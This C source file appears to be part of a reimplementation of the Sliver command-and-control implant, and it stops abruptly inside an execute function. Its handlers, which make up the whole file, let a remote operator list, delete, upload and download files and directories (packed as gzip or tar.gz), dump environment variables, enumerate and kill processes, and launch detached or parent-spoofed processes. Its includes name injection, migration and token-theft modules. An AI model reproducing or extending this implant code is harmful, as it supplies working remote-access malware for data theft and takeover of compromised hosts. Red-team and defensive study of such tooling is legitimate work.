/* src/rpc/dispatch.c - handler table and the first slice of Sliver RPCs. */
#include "sliver/rpc.h"
#include "sliver/tar.h"
#include "sliver/unsupported.h"
#include "sliver/tempfile.h"
#include "sliver/ssh.h"
#include "sliver/migrate.h"
#include "sliver/shellhost.h"
#include "sliver/execasm.h"
#include "sliver/sideload.h"
#include "handlers/handlers.h"
#include "sliver/runtime.h"

#include <errno.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#include "sliver/fs.h"
#include "sliver/log.h"
#include "sliver/platform.h"
#include "sliver/privs.h"
#include "sliver/screenshot.h"
#include "sliver/dllload.h"
#include "sliver/services.h"
#include "sliver/token.h"
#include "sliver/runas.h"
#include "sliver/inject.h"
#include "sliver/ext.h"
#include "sliver/extfiles.h"
#include "sliver/regex.h"

/* Largest argument blob a caller may hand an extension. */
#define EXT_ARGS_MAX (64u * 1024u)
#include "sliver/crypto.h"
#include "sliver/os.h"
#include "sliver/proc.h"
#include "sliver/wg_fwd.h"

/* Forward declaration: the handler table lives above the implementations. */
static int handle_ping_impl(const sliver_envelope_t *req, sliver_buf_t *out);

#define SLIVER_LS_MAX_ENTRIES 4096

typedef int (*rpc_handler_fn)(const sliver_envelope_t *req, sliver_buf_t *out);

typedef struct {
  uint32_t req_type;
  uint32_t resp_type;
  rpc_handler_fn fn;
} rpc_entry_t;

/* --- Ls ---------------------------------------------------------------- */
typedef struct {
  sliver_file_info_t *files;
  size_t count;
  size_t cap;
  int overflow;
  const char *filter; /* NULL or "" lists everything */
} ls_ctx_t;

static int ls_collect(const sliver_dir_entry_t *entry, void *ctx) {
  ls_ctx_t *c = (ls_ctx_t *)ctx;
  sliver_file_info_t *slot;

  /* `ls <dir>/<pattern>`: the Go implant splits the path and filters the listing by a glob, so
   * an entry that does not match is skipped rather than ending the walk. */
  if (c->filter != NULL && c->filter[0] != '\0' && sliver_path_match(c->filter, entry->name) == 0) {
    return 0;
  }
  if (c->count >= c->cap) {
    c->overflow = 1;
    return 1; /* stop iterating */
  }
  slot = &c->files[c->count++];
  memset(slot, 0, sizeof(*slot));
  (void)snprintf(slot->name, sizeof(slot->name), "%s", entry->name);
  slot->is_dir = entry->is_dir;
  slot->size = entry->size;
  slot->mtime = entry->mtime;
  (void)snprintf(slot->mode, sizeof(slot->mode), "%s", entry->mode);
  (void)snprintf(slot->link, sizeof(slot->link), "%s", entry->link);
  (void)snprintf(slot->uid, sizeof(slot->uid), "%s", entry->uid);
  (void)snprintf(slot->gid, sizeof(slot->gid), "%s", entry->gid);
  return 0;
}

int sliver_rpc_handle_ls(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  char cwd[1024];
  char absolute[1024];
  char dir[1024];
  char filter[256];
  char err[1280];
  sliver_dir_entry_t self2;
  ls_ctx_t ctx;
  int exists;
  int rc;

  if (sliver_ls_req_decode(req->data, req->data_len, path, sizeof(path)) != 0) {
    sliver_rpc_set_error("ls: malformed request");
    return -1;
  }
  err[0] = '\0';
  if (path[0] == '\0') {
    if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
      return -1;
    }
    (void)strncpy(path, cwd, sizeof(path) - 1);
    path[sizeof(path) - 1] = '\0';
  }
  /* Split the request the way determineDirPathFilter does: an existing directory is listed
   * as-is, anything else is `<dir>/<pattern>` (a plain file name works too, as an exact filter). */
  dir[0] = '\0';
  filter[0] = '\0';
  {
    sliver_dir_entry_t self;
    if (sliver_fs_stat(path, &self) == 0 && self.is_dir) {
      (void)snprintf(dir, sizeof(dir), "%.1023s", path);
    } else {
      char *sep = NULL;
      char *p;
      for (p = path; *p != '\0'; ++p) {
        if (*p == '/' || *p == '\\') {
          sep = p;
        }
      }
      if (sep != NULL && sep[1] != '\0') {
        *sep = '\0';
        (void)snprintf(dir, sizeof(dir), "%s%s", path[0] == '\0' ? "/" : path,
                       (path[0] == '\0' && sep == path) ? "" : "");
        (void)snprintf(filter, sizeof(filter), "%s", sep + 1);
      } else {
        (void)snprintf(dir, sizeof(dir), "%.1023s", path);
      }
    }
  }
  exists = sliver_fs_stat(dir, &self2) == 0 && self2.is_dir;
  if (!exists) {
    char why[192];
    (void)sliver_fs_error_message(why, sizeof(why));
    (void)snprintf(err, sizeof(err), "ls %s: %s", dir, why);
  }

  /* Cap the listing by what the transport can actually carry: on a 48 KiB budget a
   * 4096-entry listing would be built (2.4 MB) only to be refused at send time. */
  {
    size_t entries = SLIVER_LS_MAX_ENTRIES;
    size_t limit = sliver_rpc_reply_limit();
    if (limit != 0) {
      size_t per_entry = sizeof(sliver_file_info_t) + 3 * 128; /* name/path/link + tags */
      size_t capped = limit / per_entry;
      if (capped == 0) {
        capped = 1;
      }
      if (capped < entries) {
        entries = capped;
      }
    }
    ctx.files = (sliver_file_info_t *)calloc(entries, sizeof(sliver_file_info_t));
    ctx.count = 0;
    ctx.cap = entries;
  }
  ctx.overflow = 0;
  ctx.filter = filter;
  if (ctx.files == NULL) {
    return -1;
  }
  if (exists) {
    /* The Go implant prepends the directory itself as "." (its own size, mtime and mode), but only
     * for a plain directory listing - a filtered listing has no such row. */
    sliver_dir_entry_t self;
    if (filter[0] == '\0' && sliver_fs_stat(dir, &self) == 0) {
      const char *saved = ctx.filter;
      (void)snprintf(self.name, sizeof(self.name), ".");
      ctx.filter = NULL;
      (void)ls_collect(&self, &ctx);
      ctx.filter = saved;
    }
    (void)sliver_fs_list(dir, ls_collect, &ctx);
  }
  if (ctx.overflow) {
    LOG_WARN("rpc: ls truncated at %d entries", SLIVER_LS_MAX_ENTRIES);
  }

  /* Report the listed directory back, like the Go implant does (its Ls.Path is the directory,
   * not the pattern). */
  if (sliver_fs_abspath(dir, absolute, sizeof(absolute)) != 0) {
    (void)strncpy(absolute, dir, sizeof(absolute) - 1);
    absolute[sizeof(absolute) - 1] = '\0';
  }
  {
    char zone[64];
    int32_t zone_offset = 0;
    if (sliver_local_timezone(zone, sizeof(zone), &zone_offset) != 0) {
      zone[0] = '\0';
      zone_offset = 0;
    }
    rc = sliver_ls_encode(out, absolute, exists, zone, zone_offset, ctx.files, ctx.count, err);
  }
  free(ctx.files);
  return rc;
}

/* --- Pwd --------------------------------------------------------------- */
int sliver_rpc_handle_pwd(const sliver_envelope_t *req, sliver_buf_t *out) {
  char cwd[1024];
  (void)req;
  if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
    return -1;
  }
  return sliver_pwd_encode(out, cwd, NULL);
}

/* --- Cd ---------------------------------------------------------------- */
int sliver_rpc_handle_cd(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char cwd[1024];
  /* The path itself can be 1023 bytes. The old buffer (256) formatted both the path and the
   * platform reason with "%.*s" capped at a third of it, so a deep path came back truncated in
   * the error - the operator could not tell which directory the implant actually failed on. The
   * Go implant's os.Chdir error carries the whole path. */
  char err[1280];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_fs_chdir(p.path) != 0) {
    char why[192];
    (void)sliver_fs_error_message(why, sizeof(why));
    (void)snprintf(err, sizeof(err), "chdir %s: %s", p.path, why);
  }
  if (sliver_fs_getcwd(cwd, sizeof(cwd)) != 0) {
    (void)snprintf(cwd, sizeof(cwd), "%s", p.path);
  }
  LOG_DEBUG("rpc: cd '%s' -> %s", p.path, cwd);
  return sliver_pwd_encode(out, cwd, err);
}

/* --- Rm ---------------------------------------------------------------- */
int sliver_rpc_handle_rm(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char absolute[1024];
  char why[192];
  char err[1280];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  /* The Go handler answers with filepath.Abs(Path) and uses os.Remove/os.RemoveAll, whose errors
   * read "remove <path>: <reason>". */
  if (sliver_fs_abspath(p.path, absolute, sizeof(absolute)) != 0) {
    (void)snprintf(absolute, sizeof(absolute), "%.1023s", p.path);
  }
  /* The console eats a single backslash, so `rm C:\` arrives as `rm C:` - and to Windows `C:`
   * means "the current directory on drive C:", i.e. usually where the implant was started.
   * `rm C:\` intent is the volume root, so answer the way the root guard does. */
  if ((strlen(p.path) == 2 && p.path[1] == ':') || (sliver_fs_is_volume_root(absolute) && !p.force)) {
    /* Same wording as the Go implant: a plain error, no path prefix. */
    (void)snprintf(err, sizeof(err), "cowardly refusing to remove volume root without force");
  } else if (sliver_fs_remove(absolute, p.recursive, p.force) != 0) {
    (void)sliver_fs_error_message(why, sizeof(why));
    (void)snprintf(err, sizeof(err), "remove %s: %s", absolute, why);
  }
  return sliver_path_resp_encode(out, absolute, err);
}

/* --- Mkdir ------------------------------------------------------------- */
int sliver_rpc_handle_mkdir(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_path_req_t p;
  char err[1280];

  if (sliver_path_req_decode(req->data, req->data_len, &p) != 0) {
    return -1;
  }
  err[0] = '\0';
  /* os.MkdirAll semantics: the console's `mkdir` creates the whole missing chain in one
   * call; a single-level mkdir refused a path whose parent did not exist. */
  if (sliver_fs_mkdirs(p.path) != 0) {
    char why[192];
    (void)sliver_fs_error_message(why, sizeof(why));
    (void)snprintf(err, sizeof(err), "mkdir %s: %s", p.path, why);
  }
  return sliver_path_resp_encode(out, p.path, err);
}

/* --- Ps ---------------------------------------------------------------- */
int sliver_rpc_handle_ps(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_proc_t *procs = NULL;
  sliver_proc_info_t *infos = NULL;
  size_t count = 0;
  size_t i;
  int rc;

  /* PsReq{ bool FullInfo = 1 }: the console asks for owner/command-line/arch only with --full. */
  {
    sliver_reader_t r;
    uint32_t field, wire;
    int full = 0;
    if (req != NULL && req->data_len > 0) {
      sliver_reader_init(&r, req->data, req->data_len);
      while (sliver_reader_next(&r, &field, &wire) == 0) {
        if (field == 1 && wire == 0) {
          uint64_t v = 0;
          if (sliver_reader_varint(&r, &v) == 0) {
            full = v != 0;
          }
        } else if (sliver_reader_skip(&r, wire) != 0) {
          break;
        }
      }
    }
    if (sliver_proc_list(full, &procs, &count) != 0) {
      return sliver_ps_encode(out, NULL, 0, "ps: cannot enumerate processes");
    }
  }
  infos = (sliver_proc_info_t *)calloc(count == 0 ? 1 : count, sizeof(sliver_proc_info_t));
  if (infos == NULL) {
    sliver_proc_free(procs);
    return -1;
  }
  for (i = 0; i < count; ++i) {
    infos[i].pid = procs[i].pid;
    infos[i].ppid = procs[i].ppid;
    infos[i].exe = procs[i].exe;
    infos[i].owner = procs[i].owner;
    infos[i].session_id = procs[i].session_id;
    infos[i].cmdline = procs[i].cmdline;
    infos[i].arch = procs[i].arch;
  }
  rc = sliver_ps_encode(out, infos, count, NULL);
  free(infos);
  sliver_proc_free(procs);
  return rc;
}

/* --- Terminate --------------------------------------------------------- */
int sliver_rpc_handle_terminate(const sliver_envelope_t *req, sliver_buf_t *out) {
  int32_t pid = 0;
  int force = 0;
  char err[128];

  if (sliver_terminate_req_decode(req->data, req->data_len, &pid, &force) != 0) {
    return -1;
  }
  err[0] = '\0';
  if (sliver_proc_terminate(pid, force) != 0) {
    (void)snprintf(err, sizeof(err), "terminate %d: failed", (int)pid);
  }
  return sliver_terminate_encode(out, pid, err);
}

/* --- Env --------------------------------------------------------------- */
int sliver_rpc_handle_env(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_env_t *vars = NULL;
  sliver_env_pair_t *pairs = NULL;
  size_t count = 0;
  size_t kept = 0;
  size_t i;
  int rc;
  char wanted[256];

  /* EnvReq { Name=1 }. With a name the operator asked for that variable; without one the whole
   * block. The field was ignored before, so `env PATH` silently answered with everything. */
  wanted[0] = 0;
  if (req != NULL && req->data_len > 0) {
    sliver_reader_t r;
    uint32_t field, wire;
    sliver_reader_init(&r, req->data, req->data_len);
    while (sliver_reader_next(&r, &field, &wire) == 0) {
      if (field == 1 && wire == 2) {
        size_t n = 0;
        const uint8_t *bytes = NULL;
        if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
          return sliver_env_encode(out, NULL, 0, "env: malformed Name");
        }
        if (n >= sizeof(wanted)) {
          n = sizeof(wanted) - 1;
        }
        memcpy(wanted, bytes, n);
        wanted[n] = 0;
        continue;
      }
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_env_encode(out, NULL, 0, "env: malformed request");
      }
    }
  }
  if (sliver_env_list(&vars, &count) != 0) {
    return sliver_env_encode(out, NULL, 0, "env: cannot read environment");
  }
  pairs = (sliver_env_pair_t *)calloc(count == 0 ? 1 : count, sizeof(sliver_env_pair_t));
  if (pairs == NULL) {
    sliver_env_free(vars);
    return -1;
  }
  if (wanted[0] != 0) {
    /* The Go implant answers `env <name>` with exactly one entry built from os.Getenv: the key is
     * the name the operator typed (case kept), the value comes from the platform lookup (which is
     * case-insensitive on Windows), and a variable that is not set comes back as "<name>=" instead
     * of as nothing - zero entries made the console print no line at all. */
    const char *value = "";
    for (i = 0; i < count; ++i) {
      if (sliver_env_key_equal(vars[i].key, wanted)) {
        value = vars[i].value;
        break;
      }
    }
    pairs[0].key = wanted;
    pairs[0].value = value;
    kept = 1;
  } else {
    for (i = 0; i < count; ++i) {
      pairs[kept].key = vars[i].key;
      pairs[kept].value = vars[i].value;
      kept++;
    }
  }
  rc = sliver_env_encode(out, pairs, kept, NULL);
  free(pairs);
  sliver_env_free(vars);
  return rc;
}

/* --- Download ---------------------------------------------------------- */
/* Matches for a download request: `download <dir>` (no filter) or `download <dir>/<pat>`. */
typedef struct {
  const char *dir;
  const char *filter;
  int count;
  char first[256];
  int first_is_dir;
  int64_t first_size;
  int64_t first_mtime;
} dl_match_t;

static int dl_match_cb(const sliver_dir_entry_t *entry, void *ctx) {
  dl_match_t *m = (dl_match_t *)ctx;
  if (m->filter != NULL && m->filter[0] != '\0' && sliver_path_match(m->filter, entry->name) == 0) {
    return 0;
  }
  if (m->count == 0) {
    (void)snprintf(m->first, sizeof(m->first), "%s", entry->name);
    m->first_is_dir = entry->is_dir;
    m->first_size = entry->size;
    m->first_mtime = entry->mtime;
  }
  m->count++;
  return 0;
}

/* readSingleFile's MaxLines: a positive count keeps the first N lines, a negative one the last N. */
static size_t dl_cut_lines(const unsigned char *data, size_t len, int64_t lines) {
  size_t i;
  size_t seen = 0;

  if (len == 0 || lines == 0) {
    return 0;
  }
  if (lines > 0) {
    for (i = 0; i < len; ++i) {
      if (data[i] == '\n') {
        if (++seen == (size_t)lines) {
          return i + 1;
        }
      }
    }
    return len;
  }
  /* Tail: walk backwards counting newlines, ignoring a trailing one. */
  {
    size_t end = len;
    size_t want = (size_t)(-lines);
    if (end > 0 && data[end - 1] == '\n') {
      --end;
    }
    i = end;
    while (i > 0) {
      --i;
      if (data[i] == '\n') {
        if (++seen == want) {
          return len - (i + 1);
        }
      }
    }
    return len;
  }
}

int sliver_rpc_handle_download(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_download_req_t dl;
  char dir[1024];
  char filter[256];
  char target[1024];
  char path[1400];
  char err[1400];
  char why[192];
  dl_match_t matches;
  sliver_buf_t raw;
  unsigned char *gz = NULL;
  size_t gz_len = 0;
  const char *encoder = NULL;
  const char *errp = NULL;
  int is_dir_target = 0;
  int restricted;
  int read_files = 0;
  int unreadable = 0;
  int rc = -1;

  sliver_buf_init(&raw);
  if (sliver_download_req_decode(req->data, req->data_len, &dl) != 0) {
    sliver_rpc_set_error("download: malformed request");
    return -1;
  }
  err[0] = '\0';
  if (dl.path[0] == '\0') {
    return sliver_download_encode(out, dl.path, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                  "download: empty path");
  }
  restricted = 0;
  {
    /* RestrictedToFile is only parsed by the console's file-only commands (cat/head/tail); the
     * decoder keeps it in the request struct under the same name as the wire field. */
    restricted = dl.restricted_to_file;
  }
  if (sliver_fs_abspath(dl.path, target, sizeof(target)) != 0) {
    (void)snprintf(target, sizeof(target), "%s", dl.path);
  }
  is_dir_target = sliver_fs_is_dir(target);

  if (restricted && is_dir_target) {
    /* Same wording as the Go handler: the console shows it verbatim. */
    (void)snprintf(err, sizeof(err), "cannot complete command because target %.1023s is a directory",
                   target);
    return sliver_download_encode(out, target, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0, err);
  }

  /* Split `<dir>/<pattern>` the way determineDirPathFilter does. */
  dir[0] = '\0';
  filter[0] = '\0';
  if (is_dir_target) {
    (void)snprintf(dir, sizeof(dir), "%s", target);
  } else {
    char *sep = NULL;
    char *p;
    (void)snprintf(path, sizeof(path), "%s", target);
    for (p = path; *p != '\0'; ++p) {
      if (*p == '/' || *p == '\\') {
        sep = p;
      }
    }
    if (sep != NULL && sep[1] != '\0') {
      *sep = '\0';
      (void)snprintf(dir, sizeof(dir), "%.1023s", path[0] == '\0' ? "/" : path);
      (void)snprintf(filter, sizeof(filter), "%s", sep + 1);
    } else {
      (void)snprintf(dir, sizeof(dir), "%.1023s", path);
    }
  }
  {
    sliver_dir_entry_t info;
    if (sliver_fs_stat(dir, &info) != 0 || !info.is_dir) {
      (void)sliver_fs_error_message(why, sizeof(why));
      (void)snprintf(err, sizeof(err), "download %.1023s: %s", dir, why);
      return sliver_download_encode(out, dir, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0, err);
    }
  }

  memset(&matches, 0, sizeof(matches));
  matches.dir = dir;
  matches.filter = filter;
  (void)sliver_fs_list(dir, dl_match_cb, &matches);

  if (matches.count == 0) {
    return sliver_download_encode(out, dir, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                  "no files match pattern");
  }

  if (matches.count == 1 && filter[0] != '\0' && !matches.first_is_dir) {
    /* A single file: read (with MaxBytes/MaxLines), gzip and send. */
    int64_t limit = SLIVER_DOWNLOAD_MAX_BYTES;
    (void)snprintf(path, sizeof(path), "%.1023s/%.255s", dir, matches.first);
    if (dl.stop > dl.start && dl.stop - dl.start < limit) {
      limit = dl.stop - dl.start;
    }
    if (dl.max_bytes > 0 && dl.max_bytes < limit) {
      /* An explicit MaxBytes is a legitimate prefix request (head/hexedit/--bytes use it). Refusing it
       * broke the P2 DOWNLOAD MaxBytes=5 case, so honour it as before; beacon downloads are chunked by
       * the console with Start/Stop windows instead. */
      limit = dl.max_bytes;
    } else if (dl.max_bytes == 0) {
      /* Default request: no explicit byte range, so the whole file (or the requested Start/Stop
       * window) has to fit in one response. Say so instead of handing back a truncated file. */
      int64_t file_size = sliver_fs_size(path);
      int64_t span = (dl.stop > dl.start) ? (dl.stop - dl.start) : (file_size > dl.start ? file_size - dl.start : 0);
      if (span > limit) {
        char too_big[320];
        (void)snprintf(too_big, sizeof(too_big),
                       "download %.190s: %lld bytes exceeds the %lld byte limit of one response",
                       path, (long long)span, (long long)limit);
        return sliver_download_encode(out, path, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                      too_big);
      }
    } else if (dl.max_bytes < 0) {
      int64_t size = sliver_fs_size(path);
      int64_t want = -dl.max_bytes;
      int64_t from = size > want ? size - want : 0;
      dl.start = from;
      limit = want;
    }
    if (sliver_fs_read_chunk(path, dl.start, limit, &raw) == 0) {
      read_files = 1;
      if (dl.max_lines != 0) {
        size_t kept = dl_cut_lines(raw.data, raw.len, dl.max_lines);
        if (kept < raw.len) {
          /* MaxLines means "the first/last N lines", so Start/Stop are not meaningful here. */
          if (dl.max_lines < 0) {
            memmove(raw.data, raw.data + (raw.len - kept), kept);
          }
          raw.len = kept;
          dl.start = 0;
        }
      }
      if (sliver_gzip_compress(raw.data, raw.len, &gz, &gz_len) != 0) {
        errp = "download: cannot compress";
      } else {
        encoder = "gzip";
        /* Stop is the offset just past the bytes actually returned (the Go implant reports the
         * read window too), so the console can tell a whole file from a MaxLines cut. */
        rc = sliver_download_encode(out, path, 1, dl.start, dl.start + (int64_t)raw.len, gz, gz_len,
                                    0, read_files, encoder, 0, NULL);
        free(gz);
        sliver_buf_free(&raw);
        return rc;
      }
    } else {
      (void)sliver_fs_error_message(why, sizeof(why));
      (void)snprintf(err, sizeof(err), "download %.1023s: %s", path, why);
      errp = err;
    }
    sliver_buf_free(&raw);
    return sliver_download_encode(out, path, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0, errp);
  }

  if (restricted) {
    return sliver_download_encode(out, dir, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                  "multiple files match pattern, command is restricted to one file");
  }

  /* Directory (or several files): tar.gz, like readMultipleFiles. */
  if (filter[0] == '\0') {
    int truncated = 0;
    if (sliver_tar_build(dir, "", dl.recursive, (size_t)SLIVER_DOWNLOAD_MAX_BYTES, &raw, &read_files,
                         &unreadable, &truncated) != 0) {
      sliver_buf_free(&raw);
      return sliver_download_encode(out, dir, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                    "download: cannot pack the directory");
    }
    if (truncated) {
      /* Refuse instead of writing a frame the transport will reject (that killed the session). */
      sliver_buf_free(&raw);
      (void)snprintf(err, sizeof(err),
                     "download %.1023s: directory is larger than the %d MiB per-message limit; "
                     "download a subdirectory or use a pattern",
                     dir, (int)(SLIVER_DOWNLOAD_MAX_BYTES / (1024 * 1024)));
      return sliver_download_encode(out, dir, 0, 0, 0, NULL, 0, 0, 0, NULL, 0, err);
    }
  } else {
    /* Filtered: add just the matched files. A matched directory is counted unreadable - the Go
     * implant walks it through readMultipleFiles, which needs the pattern split per entry. */
    (void)snprintf(path, sizeof(path), "%.1023s/%.255s", dir, matches.first);
    if (matches.first_is_dir) {
      unreadable = 1;
    } else if (sliver_tar_add_file(&raw, path, matches.first, matches.first_size,
                                   matches.first_mtime) == 0) {
      read_files = 1;
    } else {
      unreadable = 1;
    }
    (void)sliver_tar_finish(&raw);
  }
  if (sliver_gzip_compress(raw.data, raw.len, &gz, &gz_len) != 0) {
    sliver_buf_free(&raw);
    return sliver_download_encode(out, dir, 0, dl.start, 0, NULL, 0, 0, 0, NULL, 0,
                                  "download: cannot compress");
  }
  rc = sliver_download_encode(out, dir, 1, 0, 0, gz, gz_len, 1, read_files, "gzip", unreadable, NULL);
  free(gz);
  sliver_buf_free(&raw);
  return rc;
}

/* --- Upload ------------------------------------------------------------ */
int sliver_rpc_handle_upload(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_upload_req_t up;
  char target[1600];
  char absolute[1024];
  char err[1600];
  unsigned char *plain = NULL;
  size_t plain_len = 0;
  const void *payload;
  size_t payload_len;
  int written = 0;
  int failed = 0;

  if (sliver_upload_req_decode(req->data, req->data_len, &up) != 0) {
    sliver_rpc_set_error("upload: malformed request");
    return -1;
  }
  err[0] = '\0';
  if (sliver_fs_abspath(up.path, absolute, sizeof(absolute)) != 0) {
    (void)snprintf(absolute, sizeof(absolute), "%.1023s", up.path);
  }

  /* The Go handler resolves the destination first: a missing directory is created, a directory
   * target takes FileName as the member name, and an existing file needs Overwrite. */
  if (!sliver_fs_exists(absolute)) {
    if (up.is_directory) {
      if (sliver_fs_mkdirs(absolute) != 0) {
        char why[192];
        (void)sliver_fs_error_message(why, sizeof(why));
        (void)snprintf(err, sizeof(err), "upload %.1023s: cannot create the directory (%s)",
                       absolute, why);
        return sliver_upload_encode(out, absolute, 0, 1, err);
      }
    }
    (void)snprintf(target, sizeof(target), "%.1023s", absolute);
  } else if (sliver_fs_is_dir(absolute)) {
    if (!up.is_directory) {
      /* `upload <local> <existing dir>`: the client's FileName names the member. */
      if (up.file_name[0] != '\0') {
        (void)snprintf(target, sizeof(target), "%.1023s/%.250s", absolute, up.file_name);
      } else {
        (void)snprintf(target, sizeof(target), "%.1023s/upload.bin", absolute);
      }
    } else {
      (void)snprintf(target, sizeof(target), "%.1023s", absolute);
    }
  } else {
    (void)snprintf(target, sizeof(target), "%.1023s", absolute);
  }

  if (!up.is_directory && !up.append && sliver_fs_exists(target) && !sliver_fs_is_dir(target) &&
      !up.overwrite) {
    /* Same wording as the Go handler. */
    (void)snprintf(err, sizeof(err), "%.1400s exists, but the overwrite flag was not set", target);
    return sliver_upload_encode(out, target, 0, 1, err);
  }

  payload = up.data;
  payload_len = up.data_len;
  if (strcmp(up.encoder, "gzip") == 0) {
    if (sliver_gzip_decompress(up.data, up.data_len, &plain, &plain_len, SLIVER_UPLOAD_MAX_BYTES) !=
        0) {
      return sliver_upload_encode(out, target, 0, 1,
                                  "upload: cannot decode the gzip payload (truncated or not gzip)");
    }
    payload = plain;
    payload_len = plain_len;
  }

  if (up.is_directory) {
    if (sliver_tar_extract(payload, payload_len, target, up.overwrite, &written, &failed) != 0) {
      free(plain);
      return sliver_upload_encode(out, target, 0, 1, "upload: cannot unpack the archive");
    }
    if (failed != 0) {
      (void)snprintf(err, sizeof(err), "%d file%s written, %d file%s skipped: some entries could not be written",
                     written, written == 1 ? "" : "s", failed, failed == 1 ? "" : "s");
    }
    free(plain);
    return sliver_upload_encode(out, target, written, failed, err);
  }

  if (sliver_fs_write_chunk(target, payload, payload_len, up.overwrite) != 0) {
    char why[192];
    (void)sliver_fs_error_message(why, sizeof(why));
    (void)snprintf(err, sizeof(err), "upload %.1200s: write failed (%.190s)", target, why);
    written = 0;
    failed = 1;
  } else {
    written = 1;
  }
  free(plain);
  return sliver_upload_encode(out, target, written, failed, err);
}

/* --- Execute ----------------------------------------------------------- */
typedef struct {
  char path[1024];
  char args[SLIVER_EXEC_MAX_ARGS][512];
  size_t argc;
  int output;
  int background;
  char stdout_path[1024];
  char stderr_path[1024];
  uint32_t ppid;
  sliver_exec_env_t env[SLIVER_EXEC_MAX_ENV];
  size_t env_count;
  int env_inherit;
  int64_t envelope_id;
} exec_job_t;

static sliver_rpc_send_fn g_rpc_send = NULL;

void sliver_rpc_set_sender(sliver_rpc_send_fn fn) { g_rpc_send = fn; }

/* Worker threads (execute, execute-windows) answer through this, so their files do not need the
 * static sender that lives in this translation unit. */
int sliver_rpc_send_async(uint64_t envelope_id, uint32_t msg_type, const void *data, size_t len) {
  if (g_rpc_send == NULL) {
    return -1;
  }
  return g_rpc_send(envelope_id, msg_type, data, len);
}

/* Default is "full" so a scheduler that never calls the setter behaves exactly
 * as before (session). The beacon clears SLIVER_CAP_TUNNEL. */
static unsigned g_rpc_caps = SLIVER_CAP_TUNNEL;

void sliver_rpc_set_capabilities(unsigned caps) { g_rpc_caps = caps; }

int sliver_rpc_has_capability(unsigned cap) { return (g_rpc_caps & cap) != 0; }

static void execute_worker(void *arg) {
  exec_job_t *job = (exec_job_t *)arg;
  const char *argv[SLIVER_EXEC_MAX_ARGS];
  sliver_buf_t out_buf;
  sliver_buf_t err_buf;
  sliver_buf_t msg;
  uint32_t pid = 0;
  uint32_t status = 0;
  size_t i;

  for (i = 0; i < job->argc; ++i) {
    argv[i] = job->args[i];
  }
  sliver_buf_init(&out_buf);
  sliver_buf_init(&err_buf);
  {
    const char *start_err = NULL;
    if (job->background) {
      /* Background: report the pid and return, the child lives on. It must not inherit the
       * implant's pipes: freeing an interactive child closes their read ends, and the child dies
       * on its first write (97 #42). */
      if (sliver_child_spawn_detached(job->path, argv, job->argc, &pid) != 0) {
        status = 1;
        start_err = "execute: cannot start process";
      }
    } else if (sliver_proc_exec(job->path, argv, job->argc, job->output, &out_buf, &err_buf,
                                &pid, &status, job->ppid, job->env, job->env_count, job->env_inherit) != 0) {
      /* Only a failure to *start* the child is an error: a non-zero exit code is
       * reported through Status like the Go implant does. The Win32 code is the
       * only way to tell "bad path" from "ppid refused" apart. */
      LOG_WARN("exec: start failed (win32 %lu, ppid %u)", sliver_child_last_error(),
               (unsigned)job->ppid);
      status = 1;
      start_err = "execute: cannot start process";
    }
    LOG_DEBUG("exec: child done status=%u out=%u err=%u, sending response", status,
              (unsigned)out_buf.len, (unsigned)err_buf.len);
    /* `output` (redirect) writes captured output to the requested files and
     * leaves the response's stdout/stderr empty, matching the Go implant. */
    if (job->output) {
      if (job->stdout_path[0] != '\0' && out_buf.len != 0) {
        (void)sliver_fs_write_chunk(job->stdout_path, out_buf.data, out_buf.len, 1);
        sliver_buf_free(&out_buf);
        sliver_buf_init(&out_buf);
      }
      if (job->stderr_path[0] != '\0' && err_buf.len != 0) {
        (void)sliver_fs_write_chunk(job->stderr_path, err_buf.data, err_buf.len, 1);
        sliver_buf_free(&err_buf);
        sliver_buf_init(&err_buf);
      }
    }
    sliver_buf_init(&msg);
    /* A transport with a per-message budget (DNS) cannot ship a megabyte of
     * directory listing; answer with an explicit error instead of a timeout. Both
     * branches must reach the send below: an earlier version encoded the error but
     * only sent inside the success branch, so the operator saw nothing at all. */
    if (sliver_rpc_reply_limit() != 0 && (out_buf.len + err_buf.len) > sliver_rpc_reply_limit()) {
      char limit_err[192];
      (void)snprintf(limit_err, sizeof(limit_err),
                     "output too large for this transport (%u bytes, limit %u); redirect it "
                     "to a file and download, or filter it on the target",
                     (unsigned)(out_buf.len + err_buf.len), (unsigned)sliver_rpc_reply_limit());
      LOG_WARN("exec: %s", limit_err);
      sliver_buf_free(&out_buf);
      sliver_buf_init(&out_buf);
      (void)sliver_execute_encode(&msg, status, NULL, 0, NULL, 0, pid, limit_err);
    } else {
      (void)sliver_execute_encode(&msg, status, out_buf.data, out_buf.len, err_buf.data,
                                  err_buf.len, pid, start_err);
    }
    if (msg.len != 0 && g_rpc_send != NULL) {
      int src = g_rpc_send(job->envelope_id, SLIVER_MSG_EXECUTE_REQ, msg.data, msg.len);
      (void)src; /* only the debug log uses it, and that may compile out */
      LOG_DEBUG("exec: response id=%lld -> %d (%u bytes)", (long long)job->envelope_id, src,
                (unsigned)msg.len);
    }
  }
  sliver_buf_free(&msg);
  sliver_buf_free(&out_buf);
  sliver_buf_free(&err_buf);
  free(job);
}

int sliver_rpc_execute_async(const sliver_envelope_t *req) {
  sliver_execute_req_t ex;
